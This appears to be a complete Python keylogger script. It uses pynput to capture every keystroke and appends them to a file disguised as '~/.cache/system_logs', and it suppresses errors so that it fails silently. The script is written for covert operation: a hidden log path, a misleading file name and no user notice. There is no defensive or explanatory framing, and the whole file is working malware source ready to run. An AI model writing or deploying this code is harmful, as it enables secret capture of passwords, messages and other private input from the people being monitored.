#!/usr/bin/env python3
import pynput.keyboard
import threading
import os

# Configuration
LOG_FILE = os.path.expanduser("~/.cache/system_logs")  # Hidden log file

def on_press(key):
    try:
        with open(LOG_FILE, "a") as f:
            if hasattr(key, 'char') and key.char:
                f.write(key.char)
            else:
                f.write(f" [{key}] ")
    except Exception as e:
        pass  # Silent fail

def main():
    # Create log file if it doesn't exist
    open(LOG_FILE, "a").close()

    # Start keylogger
    with pynput.keyboard.Listener(on_press=on_press) as listener:
        listener.join()

if __name__ == "__main__":
    main()
